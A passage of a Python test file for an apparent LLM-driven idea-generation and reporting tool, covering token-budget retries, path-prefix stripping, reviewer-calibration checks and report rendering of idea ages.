        if model == "writer":
            budgets.append(max_tokens)
            if len(budgets) == 1:
                return "thinking ran out"
            assert "JSON object only" in user
            return json.dumps({"ideas": [_idea("Retry the flaky probe", ["P1"])]})
        return json.dumps({"grounded": True, "verdict": "keep", "value": 4})

    data: dict[str, Any] = {"ideas": {}, "vectors": {}}
    out = ideas.generate(
        data, SIGNALS, {"r": tmp_path}, "d", 1, chat, "writer", "reviewer",
        None, TODAY, lambda m: None,
    )  # fmt: skip
    assert budgets == [3000, 6000] and len(out.added) == 1


def test_repo_key_prefix_is_stripped_too(tmp_path: Path) -> None:
    hub = tmp_path / ".agents"
    (hub / "skills").mkdir(parents=True)
    check = {"path": "hub/skills/x/SKILL.md"}
    assert track.strip_repo_prefix(check, hub, "hub") == {"path": "skills/x/SKILL.md"}
    kept = ideas.clean_evidence([check], hub, lambda m: None, "t", "hub")
    assert kept == [{"path": "skills/x/SKILL.md"}]


# ------------------------------------- uncalibrated reviewer, decision budget


def _proposed(n: int, value: int, created: str = "2026-11-20") -> dict[str, Any]:
    return {
        "id": f"IDEA-{created.replace('-', '')}-{n}",
        "track": "product",
        "title": f"idea {n}",
        "status": "proposed",
        "created": created,
        "seen": 1,
        "review": {"value": value, "novelty": 3, "reason": "r", "model": "m"},
    }


def _bare_run(day: str) -> dict[str, Any]:
    return {
        "day": day,
        "probes": [],
        "regressions": [],
        "recoveries": [],
        "ideas": {"added": [], "duplicates": [], "dropped": []},
        "signals": [],
    }


def test_calibration_flags_a_reviewer_that_scores_every_idea_the_same() -> None:
    same = {str(n): _proposed(n, 4) for n in range(report.CALIBRATE_LAST)}
    assert "value 4/5" in report.calibration(same)
    assert "not calibrated" in report.calibration(same)
    mixed = same | {"x": _proposed(99, 5, "2026-12-01")}  # the newest differs
    assert report.calibration(mixed) == ""
    few = {str(n): _proposed(n, 4) for n in range(report.CALIBRATE_LAST - 1)}
    assert report.calibration(few) == ""  # too few reviews to judge
    broken = same | {"y": {"id": "y", "review": {"value": "high"}}}
    assert report.calibration(broken) != ""  # an unreadable score is skipped


def test_waiting_ideas_show_their_age_and_the_decision_budget() -> None:
    ideas_ = {
        "a": _proposed(1, 4, "2026-11-20"),
        "b": _proposed(2, 3, "2026-12-20"),
        "c": _proposed(3, 5, "not a date"),
    }
    text = report.render(_bare_run("2026-12-25"), ideas_)
    assert "(seen 1x, waiting 35 days): idea 1" in text
    assert "(seen 1x, waiting 5 days): idea 2" in text
    assert "(seen 1x): idea 3" in text  # no date, no made-up age
    assert "1 idea(s) waited longer than 14 days" in text
    assert "not calibrated" not in text  # three reviews: too few to judge
